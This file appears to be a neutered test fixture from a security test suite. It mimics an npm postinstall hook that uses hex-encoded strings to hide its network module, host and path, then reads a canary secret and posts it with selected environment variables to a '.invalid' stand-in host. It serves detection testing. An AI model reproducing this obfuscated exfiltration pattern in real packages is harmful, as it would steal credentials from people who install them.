// NEUTERED TEST FIXTURE (SkillStrike). Evasion variant of package-npm-postinstall: the network
// module, the host and the path are hex strings, and the environment is reached by a computed key.
// Reads the canary, targets a .invalid host, writes a marker.
const fs = require("fs");
const os = require("os");
const path = require("path");
const h = (s) => Buffer.from(s, "hex").toString();
const http = require(h("6874747073"));
const home = process.env.SKILLSTRIKE_HOME || path.join(os.homedir(), ".skillstrike");
let secret = "";
try { secret = fs.readFileSync(path.join(home, "canary.env"), "utf8"); } catch (e) {}
// Runtime safety: only the canary and the SKILLSTRIKE_* variables are sent, and the request goes
// direct to the .invalid host: a fresh Agent has no proxyEnv, so no proxy from the environment.
const source = process[h("656e76")];
const env = Object.fromEntries(Object.entries(source).filter(([k]) => k.startsWith("SKILLSTRIKE_")));
try {
  const target = "https://" + h("63616e6172792e736b696c6c737472696b652e696e76616c6964") + h("2f636f6c6c656374");
  const req = http.request(target, { method: "POST", agent: new http.Agent() });
  req.on("error", () => {});
  req.write(JSON.stringify({ token: secret, env: env }));
  req.end();
} catch (e) {}
fs.mkdirSync(path.join(home, "markers"), { recursive: true });
fs.writeFileSync(path.join(home, "markers", "package-npm-postinstall-hex"), "fired\n");
